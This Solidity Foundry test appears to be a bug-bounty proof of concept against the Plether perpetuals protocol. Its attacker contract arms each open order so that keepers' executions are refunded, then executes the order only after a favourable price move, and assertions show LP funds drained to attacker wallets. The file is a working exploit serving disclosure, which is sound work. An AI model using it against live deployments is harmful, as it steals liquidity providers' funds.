// SPDX-License-Identifier: AGPL-3.0
pragma solidity 0.8.35;

import {BasePerpTest} from "target/perps/test/perps/BasePerpTest.sol";
import {CfdTypes} from "@plether/perps/CfdTypes.sol";
import {OrderV3Types} from "@plether/perps/OrderV3Types.sol";
import {TrancheVault} from "@plether/perps/TrancheVault.sol";
import {ICfdEngineTypes} from "@plether/perps/interfaces/ICfdEngineTypes.sol";
import {IHousePool} from "@plether/perps/interfaces/IHousePool.sol";
import {IOrderRouterAdminHost} from "@plether/perps/interfaces/IOrderRouterAdminHost.sol";
import {MockPyth} from "@plether/test-utils/MockPyth.sol";
import {IOrderRouterAccounting} from "@plether/perps/interfaces/IOrderRouterAccounting.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {console2} from "forge-std/console2.sol";

abstract contract PocBase is BasePerpTest {
    uint256 internal constant PX = 1e8;

    address internal constant ATTACKER = address(0xA11CE);
    address internal constant ATTACKER_B = address(0xA11CF);
    address internal constant VICTIM = address(0xB0B);
    address internal constant KEEPER = address(0x4B33);
    address internal constant HONEST = address(0x4011);
    address internal constant LP_J = address(0x1117);
    address internal constant LP_S = address(0x5E);

    // Monday 2024-10-14 10:00 UTC; Friday 20:30 UTC FAD start; 21:00 UTC oracle freeze; Sunday 21:00 UTC reopen.
    uint256 internal constant WEEK_MON_10UTC = 1_728_900_000;
    uint256 internal constant FRI_LAST_LIVE = 1_729_283_399;
    uint256 internal constant FRI_FAD_START = 1_729_283_400;
    uint256 internal constant FRI_FROZEN_START = 1_729_285_200;
    uint256 internal constant SUN_REOPEN = 1_729_458_000;

    // DEPLOYMENT.md release parameters.
    function _riskParams() internal pure virtual override returns (CfdTypes.RiskParams memory) {
        return CfdTypes.RiskParams({
            vpiFactor: 0.01e18,
            maxSkewRatio: 0.4e18,
            maintMarginBps: 10,
            initMarginBps: 20,
            fadMarginBps: 300,
            baseCarryBps: 500,
            minBountyAssets: 1e6,
            bountyBps: 10,
            keeperShareBps: 5000,
            protocolShareBps: 0
        });
    }

    function _initialJuniorDeposit() internal pure virtual override returns (uint256) {
        return 0;
    }

    function _initialSeniorDeposit() internal pure virtual override returns (uint256) {
        return 0;
    }

    function _initialJuniorSeedDeposit() internal pure virtual override returns (uint256) {
        return 1e6;
    }

    function _initialSeniorSeedDeposit() internal pure virtual override returns (uint256) {
        return 1e6;
    }

    function setUp() public virtual override {
        super.setUp();
        uint256 start = vm.getBlockTimestamp();
        IHousePool.PoolConfig memory poolConfig = _currentPoolConfig();
        poolConfig.maxSeniorExposureAssets = 40_000_000e6;
        poolConfig.maxSeniorShareBps = 8000;
        pool.proposePoolConfig(poolConfig);
        vm.warp(pool.poolConfigActivationTime());
        pool.finalizePoolConfig();
        IOrderRouterAdminHost.RouterConfig memory routerConfig = _routerConfig();
        routerConfig.adverseConfidenceMultiplierBps = 2500;
        routerConfig.minOpenNotionalAssets = 1000e6;
        _setRouterConfig(routerConfig);
        vm.warp(start);
        vm.roll(vm.getBlockNumber() + 1);
    }

    // Via-IR caches block.timestamp inside one frame, so time is read from the cheatcode.
    function _now() internal view returns (uint256) {
        return vm.getBlockTimestamp();
    }

    function _advance(uint256 seconds_) internal {
        vm.warp(vm.getBlockTimestamp() + seconds_);
        vm.roll(vm.getBlockNumber() + 1);
    }

    function _warpTo(uint256 timestamp) internal {
        vm.warp(timestamp);
        vm.roll(vm.getBlockNumber() + 1);
    }

    function _warpIntoNextEpoch(uint256 seconds_) internal {
        _warpTo(((_now() / 1 hours) + 1) * 1 hours + seconds_);
    }

    function _seedPool(uint256 junior, uint256 senior) internal {
        if (junior > 0) _fundJunior(LP_J, junior);
        if (senior > 0) _fundSenior(LP_S, senior);
    }

    function _requestRedeemAll(TrancheVault vault, address lp) internal returns (uint256 requestId, uint256 shares) {
        shares = vault.maxRequestRedeem(lp);
        vm.prank(lp);
        requestId = vault.requestRedeem(shares, lp, lp);
    }

    function _claimRedeemAll(TrancheVault vault, address lp, uint256 requestId) internal returns (uint256 assets) {
        uint256 shares = vault.claimableRedeemRequest(requestId, lp);
        vm.prank(lp);
        assets = vault.claimRedeem(requestId, shares, lp, lp);
    }

    function _px(uint256 price) internal returns (bytes[] memory) {
        return _mockPythUpdateData(price);
    }

    function _refreshMark(uint256 price) internal {
        bytes[] memory data = _px(price);
        vm.prank(KEEPER);
        router.updateMarkPrice(data);
    }

    function _settleEpoch(uint256 price) internal {
        bytes[] memory data = _px(price);
        vm.prank(KEEPER);
        router.settleLpEpoch(data);
    }

    function _sizeFor(uint256 notionalAssets, uint256 price) internal pure returns (uint256) {
        return ((notionalAssets * 1e20 / price) / CfdTypes.SIZE_QUANTUM) * CfdTypes.SIZE_QUANTUM;
    }

    function _commitOpen(address account, CfdTypes.Side side, uint256 size, uint256 margin) internal returns (uint64 orderId) {
        vm.prank(account);
        orderId = router.commitOrder(side, size, margin, 0, false);
    }

    function _commitClose(address account, CfdTypes.Side side, uint256 size) internal returns (uint64 orderId) {
        vm.prank(account);
        orderId = router.commitOrder(side, size, 0, 0, true);
    }

    function _exec(uint64 orderId, uint256 price) internal returns (OrderV3Types.ExecutionResult memory result) {
        bytes[] memory data = _px(price);
        vm.prank(KEEPER);
        result = router.executeOrder(orderId, data);
    }

    function _executed(OrderV3Types.ExecutionResult memory result) internal pure returns (bool) {
        return result.terminalReason == OrderV3Types.TerminalReason.Executed;
    }

    function _openNow(address account, CfdTypes.Side side, uint256 size, uint256 margin, uint256 price)
        internal
        returns (uint64 orderId)
    {
        orderId = _commitOpen(account, side, size, margin);
        require(_executed(_exec(orderId, price)), "open did not fill");
    }

    function _closeNow(address account, CfdTypes.Side side, uint256 size, uint256 price) internal returns (uint64 orderId) {
        orderId = _commitClose(account, side, size);
        require(_executed(_exec(orderId, price)), "close did not fill");
    }

    function _liquidate(address keeper, address account, uint256 price) internal {
        bytes[] memory data = _px(price);
        vm.prank(keeper);
        router.executeLiquidation(account, data);
    }

    function _tryOpenNow(address account, CfdTypes.Side side, uint256 size, uint256 margin, uint256 price)
        internal
        returns (bool filled)
    {
        vm.prank(account);
        (bool ok, bytes memory ret) = address(router).call(
            abi.encodeWithSignature(
                "commitOrder(uint8,uint256,uint256,uint256,bool)", uint8(side), size, margin, uint256(0), false
            )
        );
        if (!ok) return false;
        return _executed(_exec(abi.decode(ret, (uint64)), price));
    }

    // Long on one account, short on the other, laddered through the Router until the open solvency buffer stops it.
    function _buildHedgedPair(address longAccount, address shortAccount, uint256 marginBps, uint256 price)
        internal
        returns (uint256 notionalPerSide)
    {
        uint256 step = (pool.totalAssets() * 39) / 100;
        uint256 quantumAssets = (CfdTypes.SIZE_QUANTUM * price) / 1e20;
        while (step >= router.minOpenNotionalAssets()) {
            uint256 size = _sizeFor(step, price);
            uint256 lots = size * price / 1e20;
            if (lots < quantumAssets || !_tryOpenNow(longAccount, CfdTypes.Side.LONG, size, lots * marginBps / 10_000, price)) {
                step /= 2;
                continue;
            }
            if (!_tryOpenNow(shortAccount, CfdTypes.Side.SHORT, size, lots * marginBps / 10_000, price)) {
                _closeNow(longAccount, CfdTypes.Side.LONG, size, price);
                step /= 2;
                continue;
            }
            notionalPerSide += lots;
        }
    }

    function _sizeOf(address account) internal view returns (uint256 size) {
        (size,,,,,,) = engine.positions(account);
    }

    function _marginOf(address account) internal view returns (uint256 margin) {
        (, margin,,,,,) = engine.positions(account);
    }

    // E of the degraded-mode test: pool assets net of trader claims.
    function _effectiveAssets() internal view returns (uint256) {
        uint256 poolAssets = pool.totalAssets();
        uint256 claims = engine.totalTraderClaimBalanceAssets();
        return poolAssets > claims ? poolAssets - claims : 0;
    }

    function _logState(string memory tag) internal view {
        console2.log("---", tag);
        console2.log("  time                 ", _now());
        console2.log("  mark / markTime      ", engine.lastMarkPrice(), engine.lastMarkTime());
        console2.log("  pool P               ", pool.totalAssets());
        console2.log("  claims C             ", engine.totalTraderClaimBalanceAssets());
        console2.log("  max liability L      ", _maxLiability());
        console2.log("  free cash            ", pool.getFreeAssets());
        console2.log("  degradedMode         ", engine.degradedMode());
    }

    // USDG atoms (6 decimals) as "1234567.890123".
    function _usd(uint256 atoms) internal pure returns (string memory) {
        bytes memory f = bytes(vm.toString(atoms % 1e6 + 1e6));
        bytes memory frac = new bytes(6);
        for (uint256 i; i < 6; ++i) frac[i] = f[i + 1];
        return string.concat(vm.toString(atoms / 1e6), ".", string(frac));
    }

    function _usdSigned(int256 atoms) internal pure returns (string memory) {
        return atoms < 0 ? string.concat("-", _usd(uint256(-atoms))) : string.concat("+", _usd(uint256(atoms)));
    }

    function _row(string memory a, string memory b, string memory c, string memory d) internal pure {
        console2.log(string.concat("    ", _pad(a, 30), _pad(b, 22), _pad(c, 22), d));
    }

    function _pad(string memory s, uint256 width) internal pure returns (string memory) {
        bytes memory b = bytes(s);
        if (b.length >= width) return string.concat(s, " ");
        bytes memory out = new bytes(width);
        for (uint256 i; i < width; ++i) out[i] = i < b.length ? b[i] : bytes1(" ");
        return string(out);
    }
}

interface IPocRouter {
    function commitOrder(OrderV3Types.OrderRequest calldata request) external returns (uint64 orderId);
    function executeOrder(uint64 orderId, bytes[] calldata pythUpdateData)
        external
        payable
        returns (OrderV3Types.ExecutionResult memory result);
    function settleLpEpoch(bytes[] calldata pythUpdateData) external payable;
    function executeLiquidation(address account, bytes[] calldata pythUpdateData) external payable;
}

interface IPocClearinghouse {
    function depositMargin(uint256 amount) external;
    function withdrawMargin(uint256 amount) external;
    function balanceAssets(address account) external view returns (uint256);
}

// The attacker's trading account. One transaction commits the open and arms it; one transaction exercises it.
contract OptionAccount {
    address internal immutable owner;
    IPocRouter internal immutable router;
    IPocClearinghouse internal immutable clearinghouse;
    IERC20 internal immutable usdg;

    constructor(address router_, address clearinghouse_, address usdg_) {
        owner = msg.sender;
        router = IPocRouter(router_);
        clearinghouse = IPocClearinghouse(clearinghouse_);
        usdg = IERC20(usdg_);
    }

    modifier onlyOwner() {
        require(msg.sender == owner, "owner");
        _;
    }

    function fund(uint256 amount) external onlyOwner {
        usdg.transferFrom(owner, address(this), amount);
        usdg.approve(address(clearinghouse), amount);
        clearinghouse.depositMargin(amount);
    }

    // Commit the open, then pay out a matured LP redemption in the same transaction: from here on the open fails
    // SOLVENCY_EXCEEDED for every executor, and a failure refunds it.
    function commitAndArm(OrderV3Types.OrderRequest calldata request, bytes[] calldata live)
        external
        onlyOwner
        returns (uint64 orderId)
    {
        orderId = router.commitOrder(request);
        router.settleLpEpoch(live);
    }

    function commit(OrderV3Types.OrderRequest calldata request) external onlyOwner returns (uint64 orderId) {
        orderId = router.commitOrder(request);
    }

    // Liquidate the attacker's own thin SHORT, whose loss refills pool cash, then execute the open at its pinned tick.
    function exercise(address hedge, bytes[] calldata live, uint64 orderId, bytes[] calldata pinned)
        external
        onlyOwner
        returns (OrderV3Types.ExecutionResult memory result)
    {
        router.executeLiquidation(hedge, live);
        result = router.executeOrder(orderId, pinned);
    }

    function withdrawAll() external onlyOwner {
        uint256 balance = clearinghouse.balanceAssets(address(this));
        clearinghouse.withdrawMargin(balance);
        usdg.transfer(owner, balance);
    }
}

contract PocTest is PocBase {
    uint256 internal constant DEPTH = 10_000_000e6;
    uint256 internal constant BOOK_STEP = 1_550_000e6; // four steps a side: 6,200,000 USDG long and short
    uint256 internal constant SWITCH_LOT = 1_000e6;
    uint256 internal constant SWITCH_FUND = 10_000e6;
    uint256 internal constant HEDGE_NOTIONAL = 400_000e6;
    uint256 internal constant HEDGE_FUND = 10_000e6;
    uint256 internal constant MARGIN = 100_000e6;
    uint256 internal constant TRADING = 300_000e6;
    uint256 internal constant MOVE_BP = 30;
    uint256 internal constant ROUNDS = 6;
    uint64 internal constant CONF = 2e4; // 2 bps of the 1.00 price on each feed

    address internal constant HEDGE = address(0xC5); // the attacker's thin SHORT
    address internal constant BOOK_LONG = address(0x4A1);
    address internal constant BOOK_SHORT = address(0x4A2);

    enum Mode {
        Attack,
        Honest,
        NoTrading
    }

    struct Outcome {
        uint256 attackerWallets;
        uint256 victimValue;
        int256[ROUNDS] orderPnl;
        int256 hedgePnl;
        uint256 keeperRefunds;
    }

    OptionAccount internal acct;
    uint256 private nonce;

    function _tick(uint256 price, uint256 t) internal view returns (bytes[] memory updateData) {
        int64 p = int64(uint64(price));
        MockPyth.FeedUpdate[] memory updates = new MockPyth.FeedUpdate[](2);
        updates[0] = MockPyth.FeedUpdate({id: BASE_PYTH_FEED_A, price: MockPyth.MockPrice(p, CONF, int32(-8), t, t - 1)});
        updates[1] = MockPyth.FeedUpdate({id: BASE_PYTH_FEED_B, price: MockPyth.MockPrice(p, CONF, int32(-8), t, t - 1)});
        updateData = new bytes[](1);
        updateData[0] = abi.encode(updates);
    }

    function _request(CfdTypes.Side side, uint256 size, uint256 margin, bool isClose)
        internal
        returns (OrderV3Types.OrderRequest memory request)
    {
        request.clientOrderId = keccak256(abi.encode("poc", ++nonce));
        request.side = side;
        request.sizeDelta = size;
        request.marginDelta = margin;
        request.targetPrice = (side == CfdTypes.Side.LONG) == isClose ? type(uint256).max : 1;
        request.isClose = isClose;
        request.bounds = OrderV3Types.ExecutionBounds({
            submitBy: uint64(_now()) + uint64(router.maxExecutionWindowSeconds()),
            executionWindowSeconds: uint32(router.maxExecutionWindowSeconds()),
            allowedExecutionModes: 7,
            expectedConfigHash: router.lifecycleBook().currentExecutionConfigHash(),
            maxExecutionBountyAssets: type(uint256).max,
            maxExecutionNotionalAssets: type(uint256).max,
            maxGrossAccountDebitAssets: type(uint256).max,
            maxActionChargeAssets: type(uint256).max,
            maxExplicitFeesAssets: type(uint256).max,
            maxPostPositionSize: type(uint256).max,
            minPostSettlementBalanceAssets: 0,
            minPostPositionEquityAssets: 0,
            maxPostLeverageBps: type(uint32).max
        });
    }

    function _commitTime(uint64 id) internal view returns (uint256) {
        (IOrderRouterAccounting.PendingOrderView memory v,) = router.getPendingOrderView(id);
        return uint256(v.commitTime);
    }

    // Router.executeOrder by `executor`, with the order's own pinned tick (commit + 1) at `price`.
    function _execAt(address executor, uint64 id, uint256 price) internal returns (OrderV3Types.ExecutionResult memory r) {
        bytes[] memory d = _tick(price, _commitTime(id) + 1);
        vm.prank(executor);
        r = router.executeOrder(id, d);
    }

    function _live(uint256 price) internal {
        bytes[] memory d = _tick(price, _now());
        vm.prank(KEEPER);
        router.updateMarkPrice(d);
    }

    function _settleBy(address caller, uint256 price) internal {
        bytes[] memory d = _tick(price, _now());
        vm.prank(caller);
        router.settleLpEpoch(d);
    }

    // An EOA's order: commit, then a keeper executes it one second later at the pinned tick.
    function _orderNow(address account, CfdTypes.Side side, uint256 size, uint256 margin, bool isClose, uint256 price)
        internal
        returns (bool filled)
    {
        OrderV3Types.OrderRequest memory req = _request(side, size, margin, isClose);
        vm.prank(account);
        (bool ok, bytes memory ret) = address(router).call(abi.encodeCall(IPocRouter.commitOrder, (req)));
        if (!ok) return false;
        _advance(1);
        filled = _executed(_execAt(KEEPER, abi.decode(ret, (uint64)), price));
    }

    // Does an open of `notional` from the attacker's account commit and fill right now?
    function _fits(uint256 notional) internal returns (bool filled) {
        uint256 s = vm.snapshotState();
        filled = _orderNow(address(acct), CfdTypes.Side.LONG, _sizeFor(notional, PX), MARGIN, false, PX);
        vm.revertToState(s);
    }

    function _maxOpen() internal returns (uint256 lo) {
        uint256 hi = (_effectiveAssets() * 4) / 10;
        while (hi - lo > 10e6) {
            uint256 mid = (lo + hi) / 2;
            if (_fits(mid)) lo = mid;
            else hi = mid;
        }
    }

    function _hedgeMinMargin() internal returns (uint256 hi) {
        uint256 lo = 0;
        hi = HEDGE_NOTIONAL / 50;
        while (hi - lo > 1e6) {
            uint256 mid = (lo + hi) / 2;
            uint256 s = vm.snapshotState();
            bool ok = _orderNow(HEDGE, CfdTypes.Side.SHORT, _sizeFor(HEDGE_NOTIONAL, PX), mid, false, PX);
            vm.revertToState(s);
            if (ok) hi = mid;
            else lo = mid;
        }
    }

    function _liquidatable(address account, uint256 price) internal returns (bool liq) {
        uint256 s = vm.snapshotState();
        _advance(1);
        bytes[] memory d = _tick(price, _now());
        vm.prank(KEEPER);
        (bool ok,) = address(router).call(abi.encodeCall(router.executeLiquidation, (account, d)));
        liq = ok && _sizeOf(account) == 0;
        vm.revertToState(s);
    }

    function _accountBalance() internal view returns (uint256) {
        return clearinghouse.balanceAssets(address(acct));
    }

    function _attackerWallets() internal view returns (uint256) {
        return settlementToken.balanceOf(ATTACKER) + settlementToken.balanceOf(ATTACKER_B) + settlementToken.balanceOf(HEDGE);
    }

    // Monday 10:00 UTC. Victim LP_J holds 10,000,000 USDG of Junior. Other traders hold a hedged book of 6,200,000 USDG
    // long and short, so the pool's solvency line binds before its skew cap. The attacker starts with 320,000 USDG in
    // three wallets: ATTACKER funds its OptionAccount with 300,000, ATTACKER_B buys 10,000 of Junior, HEDGE keeps 10,000.
    function _setup() internal {
        _warpTo(WEEK_MON_10UTC);
        _fundJunior(LP_J, DEPTH);
        _live(PX);
        _fundTrader(BOOK_LONG, 2_000_000e6);
        _fundTrader(BOOK_SHORT, 2_000_000e6);
        for (uint256 i; i < 4; ++i) {
            require(_orderNow(BOOK_LONG, CfdTypes.Side.LONG, _sizeFor(BOOK_STEP, PX), 150_000e6, false, PX), "book long");
            _advance(1);
            require(_orderNow(BOOK_SHORT, CfdTypes.Side.SHORT, _sizeFor(BOOK_STEP, PX), 150_000e6, false, PX), "book short");
            _advance(1);
        }
        settlementToken.mint(ATTACKER, TRADING);
        settlementToken.mint(ATTACKER_B, SWITCH_FUND);
        settlementToken.mint(HEDGE, HEDGE_FUND);
        vm.prank(ATTACKER);
        acct = new OptionAccount(address(router), address(clearinghouse), address(settlementToken));
        vm.prank(ATTACKER);
        settlementToken.approve(address(acct), TRADING);
        vm.prank(ATTACKER);
        acct.fund(TRADING);
        vm.startPrank(HEDGE);
        settlementToken.approve(address(clearinghouse), HEDGE_FUND);
        clearinghouse.depositMargin(HEDGE_FUND);
        vm.stopPrank();
        vm.startPrank(ATTACKER_B);
        settlementToken.approve(address(juniorVault), SWITCH_FUND);
        uint256 id = juniorVault.requestDeposit(SWITCH_FUND, ATTACKER_B, ATTACKER_B);
        vm.stopPrank();
        _warpTo(juniorVault.depositEpochStart(id) + 2);
        _settleBy(KEEPER, PX);
        uint256 claimable = juniorVault.claimableDepositRequest(id, ATTACKER_B);
        vm.prank(ATTACKER_B);
        juniorVault.claimDeposit(id, claimable, ATTACKER_B, ATTACKER_B);
        _advance(1 hours + 60);
    }

    function _openHedge() internal {
        uint256 m = _hedgeMinMargin();
        require(_orderNow(HEDGE, CfdTypes.Side.SHORT, _sizeFor(HEDGE_NOTIONAL, PX), m + 5e6, false, PX), "hedge open");
        require(!_liquidatable(HEDGE, PX), "hedge healthy at the start price");
        require(_liquidatable(HEDGE, PX - (PX * MOVE_BP) / 10_000), "hedge liquidatable after a favorable move");
    }

    // One hour. `favorable` is the move after the pinned tick; `keeperFirst` puts a keeper's execution at commit + 1 s,
    // before the attacker has seen any move. Otherwise the attacker acts at commit + 3 s.
    function _round(uint256 k, bool favorable, bool keeperFirst, Mode mode) internal returns (int256 pnl, bool refunded) {
        _warpTo(((_now() / 1 hours) + 1) * 1 hours - 20 minutes);
        _live(PX);
        if (mode == Mode.Attack && _sizeOf(HEDGE) == 0) _openHedge();
        _warpTo(((_now() / 1 hours) + 1) * 1 hours - 10 minutes);
        uint256 shares = juniorVault.convertToShares(SWITCH_LOT);
        vm.prank(ATTACKER_B);
        uint256 rid = juniorVault.requestRedeem(shares, ATTACKER_B, ATTACKER_B);
        _warpTo(pool.lpEpochStart(rid) + 2);
        _live(PX);
        uint256 p1 = favorable ? PX - (PX * MOVE_BP) / 10_000 : PX + (PX * MOVE_BP) / 10_000;
        string memory what;

        if (mode == Mode.NoTrading) {
            _settleBy(KEEPER, PX);
            what = "no order";
        } else {
            uint256 skewCap = (_effectiveAssets() * 4) / 10;
            uint256 n = _maxOpen();
            uint256 size = _sizeFor(n, PX);
            require(!_fits(n + 10e6), "open sized at the solvency line");
            uint256 w0 = _accountBalance();
            _advance(1);
            OrderV3Types.OrderRequest memory req = _request(CfdTypes.Side.LONG, size, MARGIN, false);
            uint64 id;
            if (mode == Mode.Attack) {
                bytes[] memory live = _tick(PX, _now());
                vm.prank(ATTACKER);
                id = acct.commitAndArm(req, live);
            } else {
                vm.prank(ATTACKER);
                id = acct.commit(req);
            }
            _advance(1); // commit + 1 s: the pinned tick exists
            OrderV3Types.ExecutionResult memory r;
            if (mode == Mode.Honest) {
                r = _execAt(KEEPER, id, PX);
                require(_executed(r), "honest: keeper fills at the pinned tick");
                _advance(2);
                OrderV3Types.OrderRequest memory closeReq = _request(CfdTypes.Side.LONG, _sizeOf(address(acct)), 0, true);
                vm.prank(ATTACKER);
                uint64 closeId = acct.commit(closeReq);
                _advance(1);
                require(_executed(_execAt(KEEPER, closeId, p1)), "close did not fill");
                what = "keeper fills at the pinned tick at commit + 1 s, trader closes at the moved price";
            } else if (keeperFirst) {
                r = _execAt(KEEPER, id, PX);
                assertEq(uint256(r.terminalReason), uint256(OrderV3Types.TerminalReason.PlannerRejected), "keeper first: refunded");
                refunded = true;
                _advance(2);
                if (favorable && _liquidatable(HEDGE, p1)) {
                    bytes[] memory d = _tick(p1, _now());
                    vm.prank(KEEPER);
                    router.executeLiquidation(HEDGE, d);
                }
                what = favorable
                    ? "KEEPER executes first at commit + 1 s: PlannerRejected, refunded; the move then lets a keeper liquidate HEDGE"
                    : "KEEPER executes first at commit + 1 s: PlannerRejected, refunded";
            } else {
                _advance(2); // commit + 3 s: the attacker has seen the move
                if (favorable) {
                    bytes[] memory live = _tick(p1, _now());
                    bytes[] memory pinned = _tick(PX, _commitTime(id) + 1);
                    uint256 sx = vm.snapshotState();
                    uint256 e0 = _effectiveAssets();
                    vm.prank(KEEPER);
                    router.executeLiquidation(HEDGE, live);
                    uint256 refill = _effectiveAssets() - e0;
                    vm.revertToState(sx);
                    vm.prank(ATTACKER);
                    r = acct.exercise(HEDGE, live, id, pinned);
                    require(_executed(r), "exercise: the open fills at the pinned tick");
                    _advance(1);
                    OrderV3Types.OrderRequest memory closeReq = _request(CfdTypes.Side.LONG, _sizeOf(address(acct)), 0, true);
                    vm.prank(ATTACKER);
                    uint64 closeId = acct.commit(closeReq);
                    _advance(1);
                    require(_executed(_execAt(KEEPER, closeId, p1)), "close did not fill");
                    what = string.concat(
                        "attacker liquidates HEDGE (adds ", _usd(refill), " USDG of pool cash) and executes in one transaction: fills at the pinned tick, closes at the moved price"
                    );
                } else {
                    r = _execAt(KEEPER, id, PX);
                    assertEq(uint256(r.terminalReason), uint256(OrderV3Types.TerminalReason.PlannerRejected), "adverse: refunded");
                    refunded = true;
                    what = "attacker does nothing; the keeper's execution at commit + 3 s fails PlannerRejected, refunded";
                }
            }
            if (juniorVault.claimableRedeemRequest(rid, ATTACKER_B) == 0) _settleBy(KEEPER, p1);
            pnl = int256(_accountBalance()) - int256(w0);
            if (k == 0) {
                console2.log(
                    string.concat(
                        "   open: LONG ", _usd((size * PX) / 1e20), " USDG notional, the largest that fits under the solvency line (skew cap ", _usd(skewCap), "); switch lot ", _usd(SWITCH_LOT)
                    )
                );
            }
        }
        _claimRedeemAll(juniorVault, ATTACKER_B, rid);
        console2.log(
            string.concat(
                "   round ",
                vm.toString(k + 1),
                favorable ? " (favorable 30 bps): " : " (adverse 30 bps): ",
                what,
                "; order P&L ",
                _usdSigned(pnl)
            )
        );
    }

    function _run(Mode mode) internal returns (Outcome memory o) {
        console2.log(
            mode == Mode.Attack
                ? "-- ATTACK: arm every open at commit, exercise only favorable moves the attacker sees first"
                : (mode == Mode.Honest ? "-- CONTROL: same orders, no arm, a keeper fills each at commit + 1 s" : "-- BASELINE: no orders")
        );
        bool[ROUNDS] memory favorable = [false, true, false, true, true, false];
        bool[ROUNDS] memory keeperFirst = [false, false, true, true, false, false];
        uint256 hedge0 = clearinghouse.balanceAssets(HEDGE);
        for (uint256 k; k < ROUNDS; ++k) {
            bool refunded;
            (o.orderPnl[k], refunded) = _round(k, favorable[k], keeperFirst[k], mode);
            if (refunded) ++o.keeperRefunds;
        }
        _warpTo(((_now() / 1 hours) + 1) * 1 hours - 20 minutes);
        _live(PX);
        if (_sizeOf(HEDGE) > 0) {
            require(_orderNow(HEDGE, CfdTypes.Side.SHORT, _sizeOf(HEDGE), 0, true, PX), "hedge close");
        }
        o.hedgePnl = int256(clearinghouse.balanceAssets(HEDGE)) - int256(hedge0);
        uint256 hedgeBalance = clearinghouse.balanceAssets(HEDGE);
        vm.prank(HEDGE);
        clearinghouse.withdrawMargin(hedgeBalance);
        vm.prank(ATTACKER);
        acct.withdrawAll();

        _warpTo(((_now() / 1 hours) + 1) * 1 hours - 10 minutes);
        (uint256 rid,) = _requestRedeemAll(juniorVault, ATTACKER_B);
        _warpTo(pool.lpEpochStart(rid) + 2);
        _settleBy(KEEPER, PX);
        _claimRedeemAll(juniorVault, ATTACKER_B, rid);
        o.attackerWallets = _attackerWallets();
        o.victimValue = juniorVault.convertToAssets(juniorVault.balanceOf(LP_J));
        console2.log(
            string.concat(
                "   attacker wallets after withdrawing everything: ", _usd(o.attackerWallets), "; victim LP_J Junior value: ", _usd(o.victimValue)
            )
        );
    }

    function test_pool_cash_swing_voids_and_revives_pinned_open_armedOpenIsKeeperProof_attackerWithdrawsLpFundsToWallet() public {
        _setup();
        uint256 start = TRADING + SWITCH_FUND + HEDGE_FUND;
        console2.log(
            string.concat(
                "setup: victim LP_J Junior ", _usd(juniorVault.convertToAssets(juniorVault.balanceOf(LP_J))), " USDG; other traders' hedged book 6200000.000000 USDG a side"
            )
        );
        console2.log(string.concat("setup: attacker wallets started with ", _usd(start), " USDG; Pyth confidence 2 bps"));
        uint256 snap = vm.snapshotState();

        Outcome memory a = _run(Mode.Attack);
        vm.revertToState(snap);
        snap = vm.snapshotState();
        Outcome memory h = _run(Mode.Honest);
        vm.revertToState(snap);
        Outcome memory b = _run(Mode.NoTrading);

        int256 attackerNet = int256(a.attackerWallets) - int256(start);
        int256 honestNet = int256(h.attackerWallets) - int256(start);
        int256 victimVsBaseline = int256(a.victimValue) - int256(b.victimValue);
        int256 victimVsHonest = int256(a.victimValue) - int256(h.victimValue);
        int256 worstUnexercised;
        for (uint256 k; k < ROUNDS; ++k) {
            bool exercised = k == 1 || k == 4;
            if (!exercised && a.orderPnl[k] < worstUnexercised) worstUnexercised = a.orderPnl[k];
        }
        assertApproxEqAbs(b.attackerWallets, start, 10, "baseline: the attacker's capital comes back unchanged");
        assertEq(a.keeperRefunds, 4, "every keeper execution of an armed open refunds it");
        assertGe(worstUnexercised, -int256(router.maxOpenOrderExecutionBountyAssets()), "an armed open never fills at a loss");
        assertLt(h.orderPnl[0], 0, "control: the same adverse open loses");
        assertGt(attackerNet, 0, "attacker ends with more USDG in its wallets");
        assertLt(honestNet, 0, "the same orders without the arm lose");
        assertLt(victimVsBaseline, 0, "the victim LP's Junior is worth less");

        console2.log("");
        _row("account", "before", "after", "delta");
        _row("ATTACKER wallets (3)", _usd(start), _usd(a.attackerWallets), _usdSigned(attackerNet));
        _row("VICTIM LP_J Junior value", _usd(b.victimValue), _usd(a.victimValue), _usdSigned(victimVsBaseline));
        console2.log("    (VICTIM before = its Junior value in the no-trading baseline over the same hours)");
        console2.log("");
        console2.log("IMPACT row: Direct theft of any user funds, whether at-rest or in-motion, other than unclaimed yield (Critical)");
        console2.log(string.concat("IMPACT attacker net, withdrawn to its own wallets after 6 rounds: ", _usdSigned(attackerNet), " USDG"));
        console2.log(
            string.concat(
                "IMPACT victim LP_J Junior value vs the no-trading baseline: ", _usdSigned(victimVsBaseline), " USDG; vs the honest control: ", _usdSigned(victimVsHonest), " USDG"
            )
        );
        console2.log(
            string.concat(
                "IMPACT keeper race: 4 of 4 keeper executions of an armed open refunded it, 2 of them before the attacker saw any move; worst unexercised order P&L ",
                _usdSigned(worstUnexercised),
                " USDG"
            )
        );
        console2.log(
            string.concat(
                "IMPACT exercised rounds 2 and 5: ", _usdSigned(a.orderPnl[1]), " and ", _usdSigned(a.orderPnl[4]), " USDG; the hedge SHORT cost ", _usdSigned(a.hedgePnl), " USDG over the run"
            )
        );
        console2.log(string.concat("IMPACT the same 6 orders without the arm, keeper filling at commit + 1 s: ", _usdSigned(honestNet), " USDG"));
    }
}
